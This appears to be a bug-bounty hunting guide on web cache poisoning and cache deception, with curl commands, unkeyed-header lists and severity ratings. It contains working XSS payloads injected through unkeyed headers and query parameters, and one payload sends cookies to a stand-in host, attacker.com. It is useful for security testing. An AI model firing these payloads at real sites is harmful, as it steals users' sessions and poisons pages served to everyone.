# Hunt: Web Cache Poisoning

## Overview

Web cache poisoning injects malicious content into a cache so it's served to all users. Requires:
1. An **unkeyed input** — something the cache ignores in its cache key but the app uses in its response
2. The app **reflects** that input in the response
3. The response is **cached**

## Understanding Cache Keys

Cache key = what makes two requests "the same" to the cache.
- Usually: `method + URL + (sometimes) headers`
- Typically NOT keyed: query string parameters (sometimes), headers like `X-Forwarded-Host`, custom headers

## Methodology

### Step 1: Find Unkeyed Inputs

```bash
# Param Miner (Burp Extension) — does this automatically
# Manual: Add random header, check if response changes

curl -s "https://target.com/page" \
  -H "X-Forwarded-Host: test-$(openssl rand -hex 4).com" \
  -v 2>&1 | grep -i "x-forwarded-host\|test-"

curl -s "https://target.com/page" \
  -H "X-Original-URL: /evil"
```

**Check response for reflection of unkeyed input.**

### Step 2: Confirm It's Cached

```bash
# Look for cache headers in response
X-Cache: HIT / MISS
CF-Cache-Status: HIT / MISS
Age: (seconds since cached)
Vary: (what IS keyed)

# Send same request twice, look for X-Cache: HIT on second
curl -sI "https://target.com/page"  # → X-Cache: MISS
curl -sI "https://target.com/page"  # → X-Cache: HIT
```

### Step 3: Poison It

```bash
# Inject into unkeyed header with XSS payload
curl "https://target.com/page" \
  -H 'X-Forwarded-Host: "></script><script>alert(document.domain)</script>'

# Check if it cached
curl "https://target.com/page"  # → does it contain the XSS?
```

## Common Unkeyed Headers

```
X-Forwarded-Host
X-Host
X-Forwarded-For
X-Original-URL
X-Rewrite-URL
X-Forwarded-Scheme
X-Forwarded-Proto
X-HTTP-Method-Override
X-Forwarded-Port
Forwarded
```

## Unkeyed Query Parameters

```bash
# Some caches ignore unknown parameters
# If reflected in response but ignored by cache key:
https://target.com/?utm_source=<script>alert(1)</script>
https://target.com/?fbclid=<script>alert(1)</script>
https://target.com/?gclid="><svg onload=alert(1)>

# Parameter Miner in Burp automates this
```

## Reflected XSS + Cache = Stored XSS

```bash
# Normally reflected XSS requires tricking individual users
# Cached XSS executes for ALL users who visit the poisoned URL

# 1. Reflect XSS via unkeyed header
curl "https://target.com/api/endpoint" \
  -H 'X-Forwarded-Host: "><script>fetch("https://attacker.com/?c="+document.cookie)</script>'

# 2. Confirm cached (X-Cache: HIT)
# 3. Any user hitting /api/endpoint gets the XSS
```

## Cache Poisoning for Open Redirect

```bash
# If response includes Location header using X-Forwarded-Host
curl "https://target.com/login" \
  -H "X-Forwarded-Host: attacker.com"

# Response: Location: https://attacker.com/callback
# If cached → all users redirected to attacker
```

## Cache Deception vs Cache Poisoning

**Poisoning**: Make the cache serve YOUR malicious content to victims  
**Deception**: Make the cache store VICTIM's private content, then access it

```bash
# Cache deception example
# If /profile is not cached but /profile/anything.css is:
# Trick victim to visit:
https://target.com/profile/nonexistent.css

# Cache stores their profile page under that URL
# You then fetch it:
curl "https://target.com/profile/nonexistent.css"
```

## Fat GET Attack

```bash
# Some caches use URL as key but app parses GET body
GET /search HTTP/1.1
Host: target.com

q=<script>alert(1)</script>
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Cache poisoning → reflected XSS → stored (all users) | Critical |
| Cache poisoning → open redirect (all users) | Medium-High |
| Cache poisoning → sensitive data disclosure | High |
| Cache deception → auth content leakage | High |
| Cache poisoning on CDN layer (global) | Critical |
